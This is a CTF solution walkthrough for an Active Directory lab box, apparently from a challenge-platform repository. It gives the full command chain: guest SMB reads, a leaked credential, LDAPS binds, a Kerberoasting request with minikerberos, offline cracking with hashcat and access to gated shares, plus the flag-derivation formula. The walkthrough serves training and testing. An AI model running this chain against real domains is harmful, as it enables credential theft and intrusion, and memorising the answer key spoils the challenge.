# domainzero-veteran-breachlog — live-platform walkthrough

Verified for real on 2026-12-17: built the box image, provisioned a
real per-team instance through a live `ctf-orchestrator`, and walked
the complete 10-flag chain for real, including a genuine Kerberoasting
attack against the box's real Samba AD DC and a real extracted
`$krb5tgs$23$...` hash. No bugs found;
`tests/test_phase21_domainzero_veteran_breachlog.py` (docker backend)
passes cleanly, all 3 tests.

Re-verified 2026-12-31: the Kerberoasting step's recommended tooling
changed. Impacket (0.12.0 and 0.13.1) now fails every TGS-REQ against
this box's Samba KDC with `KRB_AP_ERR_INAPP_CKSUM` -- confirmed by
direct reproduction, including Impacket's own ccache-reuse path (`-k
-no-pass` against a ccache from a real `kinit`+`kvno`), which this doc
previously recommended as the workaround. `minikerberos`'s
`minikerberos-kerberoast` CLI (a separate implementation) succeeds
immediately -- see the updated command block below and
[`README.md`](README.md) for the full explanation.

## Verified chain

```
# Flags 1-3: guest SMB recon on "siem-exports"
smbclient //<host>/siem-exports -p <smb_port> -N -c "get welcome.txt -"
smbclient //<host>/siem-exports -p <smb_port> -N -c "get case-index.txt -"
smbclient //<host>/siem-exports -p <smb_port> -N -c "get incident-2026-1118.log -"
# -> a DEBUG trace line in the log leaks a.reyes / Threat-Hunter-99!

# Flag 4: that credential genuinely binds over LDAPS; its own
# description hints at the Kerberoastable SPN (svc-reports-sync)
LDAPTLS_REQCERT=never ldapsearch -x -H ldaps://<host>:<ldaps_port> \
    -D "CN=a.reyes,CN=Users,DC=domainzero,DC=local" -w 'Threat-Hunter-99!' \
    -b "DC=domainzero,DC=local" "(sAMAccountName=a.reyes)" description

# The real Kerberoasting chain against the box's own KDC (port 88).
# Impacket (0.12.0 and 0.13.1) fails here with KRB_AP_ERR_INAPP_CKSUM
# on every TGS-REQ it makes or authenticates with -- confirmed by
# direct reproduction, re-checked 2026-12-31 -- regardless of whether
# you use its own GetUserSPNs.py directly or feed it a ccache from a
# real kinit+kvno via -k. minikerberos (a separate implementation)
# works immediately; AES etypes must be forced since its default
# etype list still includes the same broken RC4 path:
pip install minikerberos
minikerberos-kerberoast \
    "kerberos+password://DOMAINZERO.LOCAL\a.reyes:Threat-Hunter-99!@<host>" \
    DOMAINZERO.LOCAL svc-reports-sync -e 18
# -> a real $krb5tgs$23$... hash for svc-reports-sync (still
# RC4-encrypted -- that's the account's own stored key, independent of
# the AES etype the request negotiated)
# Crack it offline (hashcat -m 19700 / john) -> Autumn-Sync-2024!

# Flag 5: the cracked password binds as svc-reports-sync over LDAPS
LDAPTLS_REQCERT=never ldapsearch -x -H ldaps://<host>:<ldaps_port> \
    -D "CN=svc-reports-sync,CN=Users,DC=domainzero,DC=local" -w 'Autumn-Sync-2024!' \
    -b "DC=domainzero,DC=local" "(sAMAccountName=svc-reports-sync)" description

# Flags 6-7: the domain-auth-gated "ir-case-files" share
smbclient //<host>/ir-case-files -p <smb_port> -U 'svc-reports-sync%Autumn-Sync-2024!' -c "get readme.txt -"
smbclient //<host>/ir-case-files -p <smb_port> -U 'svc-reports-sync%Autumn-Sync-2024!' -c "get handoff-notes.txt -"

# Flags 8-9: "ir-privileged-ops", gated by real Samba group membership
# (@IR-Responders), not a per-account ACL
smbclient //<host>/ir-privileged-ops -p <smb_port> -U 'svc-reports-sync%Autumn-Sync-2024!' -c "get access-confirmed.txt -"
smbclient //<host>/ir-privileged-ops -p <smb_port> -U 'svc-reports-sync%Autumn-Sync-2024!' -c "get notes.txt -"

# Flag 10 (AD-native finale): krbtgt's own description, readable by
# any authenticated domain account under AD's default ACLs
LDAPTLS_REQCERT=never ldapsearch -x -H ldaps://<host>:<ldaps_port> \
    -D "CN=a.reyes,CN=Users,DC=domainzero,DC=local" -w 'Threat-Hunter-99!' \
    -b "DC=domainzero,DC=local" "(sAMAccountName=krbtgt)" description
```

Every flag value is `HLC{<10 hex chars>}`, independently cross-checked
against `hmac.new(team_secret, f"domainzero-veteran-breachlog:{n}", hashlib.sha256).hexdigest()[:10]`
for the `team_secret` the orchestrator was given at instance-create
time -- confirming a live submission on the real platform accepts
these. The Kerberoasting step itself is easiest run from a disposable
container with `--network host` against the box's published KDC port
(`docker run --rm --network host python:3.11-slim bash -c '...'`,
`pip install minikerberos` inside it) rather than needing it
pre-installed on your own machine.
